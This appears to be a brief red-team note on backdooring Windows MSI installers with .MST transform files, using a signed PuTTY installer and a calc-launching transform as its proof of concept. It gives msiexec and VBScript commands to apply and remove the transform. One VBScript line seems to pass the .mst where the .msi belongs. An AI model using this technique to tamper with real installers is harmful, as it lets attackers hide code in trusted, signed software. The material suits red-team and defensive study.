# MSI Backdoors

## .MST Transforms

.MST files represent changes/transforms to be applied to original MSI so that it behaves differently

By themselves, they cannot be used directly. Rather MSIEXEC has to merge them while running original installer.

Also, original input .MSI that was used to produce that .MST needs to be present side-by-side of that .MST (in same directory!)

(1) "Backdoor" original (even digitally signed!) .MSI installer with following command:

```plain
cmd> msiexec /i "putty-0.67-installer.msi" TRANSFORMS=putty-run-calc.mst
```

(2) Install through COM (here's VBScript):

```plain
With CreateObject("WindowsInstaller.Installer")
 .UILevel = 2
    .InstallProduct("putty-run-calc.mst"), "TRANSFORMS=putty-run-calc.mst"
End With
```

To UNINSTALL your MSI (and therefore undo changes introduced by .MST), follow:

(1) Uninstall quietly from command line:

```plain
cmd> msiexec /q /x putty-0.67-installer.msi
```

(2) Uninstall through COM (here's VBScript):

```plain
With CreateObject("WindowsInstaller.Installer")
 .UILevel = 2
 .InstallProduct "putty-0.67-installer.msi", "REMOVE=ALL"
End With
```
